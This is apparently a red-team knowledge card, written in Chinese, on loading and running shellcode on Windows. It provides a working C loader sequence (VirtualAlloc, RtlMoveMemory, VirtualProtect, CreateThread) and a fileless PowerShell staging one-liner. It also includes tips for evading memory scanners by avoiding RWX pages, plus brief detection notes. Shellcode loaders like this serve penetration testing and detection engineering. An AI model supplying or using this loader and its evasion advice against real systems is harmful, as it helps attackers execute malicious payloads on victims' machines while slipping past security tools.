# Windows 加载器基础（R-SHC-05）

- 服务：Windows 本地 shellcode 加载（Win32 API） ｜ 端口：— ｜ 动作：按 VirtualAlloc→写内存→VirtualProtect→CreateThread 顺序在进程内执行 shellcode ｜ 工具：Win32 API（`VirtualAlloc`、`RtlMoveMemory`、`VirtualProtect`、`CreateThread`）、PowerShell 反射（`Marshal`、`Add-Type`） ｜ 适用系统与版本：Windows 10/11 x64（Win32 API）；PowerShell 5.1 / 7.x ｜ 前提：目标进程与调用方同位数、具备可执行内存分配权限 ｜ 占位符：`<SHELLCODE_FILE>`、`<SHELLCODE_B64>` ｜ 证据状态：文档核对

## 典型调用顺序

```c
// 1) VirtualAlloc 申请可读写内存（或 RWX）；2) RtlMoveMemory/memcpy 写入 shellcode
// 3) VirtualProtect 改保护；4) CreateThread 执行；5) WaitForSingleObject 等结束
LPVOID mem = VirtualAlloc(NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
RtlMoveMemory(mem, buf, len);
DWORD oldProt;
VirtualProtect(mem, len, PAGE_EXECUTE_READ, &oldProt);
HANDLE h = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
WaitForSingleObject(h, INFINITE);
```
条件：在自有进程中加载一段来自 `<SHELLCODE_FILE>`、已读入 `buf`（长度 `len`）的 shellcode 时使用；按 x64 编译，调用方与目标进程同位数。
作用：`VirtualAlloc` 以 `MEM_COMMIT | MEM_RESERVE` 申请可读写私有内存，`RtlMoveMemory` 把字节拷入，`VirtualProtect` 将页改为 `PAGE_EXECUTE_READ`，`CreateThread` 以该内存为入口起线程，`WaitForSingleObject` 等线程结束。

判读（文档核对）：
- `VirtualAlloc` 分配必须 `MEM_COMMIT`；只 `MEM_RESERVE` 不能写。
- 先把页设成 `PAGE_READWRITE` 写入、再 `PAGE_EXECUTE_READ` 执行，比直接申请 RWX 更少被内存扫描命中（RWX 私有大页是常见告警特征）。
- `CreateThread` 入口是 `LPTHREAD_START_ROUTINE`；shellcode 结束时最好用 `exit` 或 `ExitThread`，否则从入口 `ret` 会落到未定义地址。

## PowerShell 内联变体（文档核对）

`$buf = [Convert]::FromBase64String('<SHELLCODE_B64>'); $mem = [System.Runtime.InteropServices.Marshal]::AllocHGlobal($buf.Length); [System.Runtime.InteropServices.Marshal]::Copy($buf, 0, $mem, $buf.Length)`
条件：仅用于授权测试，需要把 shellcode 字节数组放进非托管内存（无文件形态）时使用。
作用：`FromBase64String` 还原字节；`AllocHGlobal` 按字节长度申请非托管内存（默认 RW）；`Copy` 把字节拷入该内存。之后还需修改页保护（`VirtualProtect`）并通过 `Calli` 或 `Add-Type` 声明的 P/Invoke 调用，否则直接跳转会被 DEP 拦下。

判读：`AllocHGlobal` 得到的内存默认 RW，直接跳转会被 DEP 拦下；要配合 `VirtualProtect` 或 `VirtualAlloc` 完成改保护，相关机制见 [检测响应/内存与执行环境/进程注入家族](../../../检测响应/内存与执行环境/进程注入家族/README.md)。

## 预期输出与失败分支

- 跳转到内存后进程崩溃：页仍是 NX（没调 `VirtualProtect`）或架构/位数不匹配。
- `VirtualAlloc` 返回 NULL：配额不足或参数缺 `MEM_COMMIT`。
- 杀软拦截：`CreateThread` 指向非模块内存属于强特征，见 [检测观测.md](检测观测.md)。

## 对应检测观测

- Sysmon EventID 8（CreateRemoteThread）/ 10（ProcessAccess）；ETW 的 `VirtualAlloc`/`VirtualProtect` 调用链；内存扫描针对 RWX 与私有可执行页。

## 来源与许可

- 项目自行补写，MIT 许可；API 名称与参数含义依据 Microsoft Win32 文档（文档 CC BY 4.0）；本卡为文档核对，未在 Windows 实机执行。
